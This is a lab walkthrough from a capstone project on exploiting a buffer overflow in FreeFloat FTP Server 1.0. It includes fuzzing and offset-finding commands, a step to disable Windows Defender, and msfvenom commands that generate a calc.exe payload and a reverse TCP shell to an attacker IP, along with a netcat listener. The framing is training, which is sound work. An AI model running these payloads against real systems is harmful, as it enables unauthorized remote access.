### Configuration

Configuration for this vulnerable app is pretty straight forward and easy. Download the vulnerable app [here](https://www.exploit-db.com/apps/687ef6f72dcbbf5b2506e80a375377fa-freefloatftpserver.zip). Navigate to the downloaded zip file, extract the files, go into the extracted files, go to Win32 and run FTPServer.exe. It should look like below when started (you may have to look at hidden icons on bottom right for it to pop up).

![](https://github.com/richnadeau/Capstone/blob/main/FreeFloat-FTP-1.0/Screenshots/FreeFloat-Exe-Running.JPG?raw=true)

Go and make sure Windows Defender (Including realtime protected, firewall, etc.) is all turned off as well so that nothing interrupts the exploit.

### Exploitation

The exploitation for this vulnerable app is not so straight forward. First we will need to fuzz the service to see what the string size is when it crashes. We can use meterpreter to help with fuzzing FTP.

`use auxiliary/fuzzers/ftp/ftp_pre_post`

`set RHOSTS TARGET.IP`

`exploit`

![](https://github.com/richnadeau/Capstone/blob/main/FreeFloat-FTP-1.0/Screenshots/Fuzz.JPG?raw=true)

**NOTE**: Play with the options of this module to get the most accurate string size for when the app actually crashes. Keep the string size it crashes at in mind as we move forward.

Instead, we can also use a python script that we can create to find out at which byte the program crashes. I made one called [fuzzer.py](https://github.com/richnadeau/Capstone/blob/main/FreeFloat-FTP-1.0/Python/Fuzzer.py) that worked in this instance.

Once we get a general idea about what byte the program crashes at, we can start to narrow down which exact byte it is by generating a random pattern using `msf-pattern_create -l 300` (I used 300 as that is when the fuzzer told me my program crashed at). Now we can adjust our initial fuzzer script to help us find the exact byte in which the program crashes. I mad a modified script called [Fuzzer-Pattern.py](https://github.com/richnadeau/Capstone/blob/main/FreeFloat-FTP-1.0/Python/Fuzzer-Pattern.py) where I put the generated pattern into the script as the variable "pattern".

After this pattern script is ran, the FreeFloat FTP program will have crashed and the EIP would have changed. You can see the EIP using a debugger such as Immunity debugger on the host machine.

![](https://github.com/richnadeau/Capstone/blob/main/FreeFloat-FTP-1.0/Screenshots/EIP-Pattern.jpg?raw=true)

Copy this EIP and insert in the following command:

`msf-pattern_offset -q 34694133`

It will then tell you the exact match which is what byte the program crashed at which is extremely crucial information for the exploit to work.

Next we will need to find our bad code, this is sometimes an extremely tedious process, but in this instance the bad characters are 00, 0A, and 0D. For more info on how to find these bad characters, check out the YouTube video linked at the bottom if interested.

For our exploit script, on our Kali VM we will want to generate our malicious shellcode to insert into the python script. You can generate many different types of commands to run using this Buffer Overflow program. 

This one is one that generates bad shellcode that launches calc.exe on the target's computer.

`msfvenom -p windows/exec CMD=calc.exe EXITFUNC=thread -f c -b '\x00\x0a\x0d'`

This one is one that generates bad shellcode that connects to anyone listening on port 4444 (which will be us).

`msfvenom -p windows/shell_reverse_tcp lhost=192.168.75.131 lport=4444 EXITFUNC=thread -f c -b '\x00\x0a\x0d'`

We will also want to be listening for connections if we run the second shellcode example. Listen on port 4444 using this netcat command.

`nc -nvlp 4444`

Now we can edit and run the [Python script](https://github.com/richnadeau/Capstone/blob/main/FreeFloat-FTP-1.0/Python/Exploit-2.py) here to try and exploit the FreeFloat FTP server. Edit the target IP (s.connect), the malicious shell code you generated should be inserted in the script as well (pwn_code),  and pay attention to the string size as well since we will need to edit that to make sure the application inserts what we need at the right place (Payload). Needs to be 'A'*251! In my example, remember that my program crashed at exactly 251 bytes).

**NOTE**: The JMP ESP was found by using immunity debugger on my own instance and nop_slides is there to separate the EIP from the pwn_code used. This script only works in my instance as the user will need to find the JMP ESP for their running FTPServer. Unfortunatley, the JMP ESP changes everytime the machine is rebooted, so it can be a little tricky to exploit.

### Storyboard

The original storyboard for this box is that the Nazgul (attackers) were trying to gain access to the inner part of the city, the white tree of Gondor. In order to gain access, the can get control of it by finding a hole (FreeFloat FTP) in the inner walls and gaining access to Denethor that way. By having access to Denethor and his account, they can burn down White Tree of Gondor and take over the rest of the city. 

NOTE: This storyboard will have to change as I believe they want this on the Rivendell Domain instead of the Gondor domain. 

### Sources

https://www.youtube.com/watch?v=D4kETAG2kaU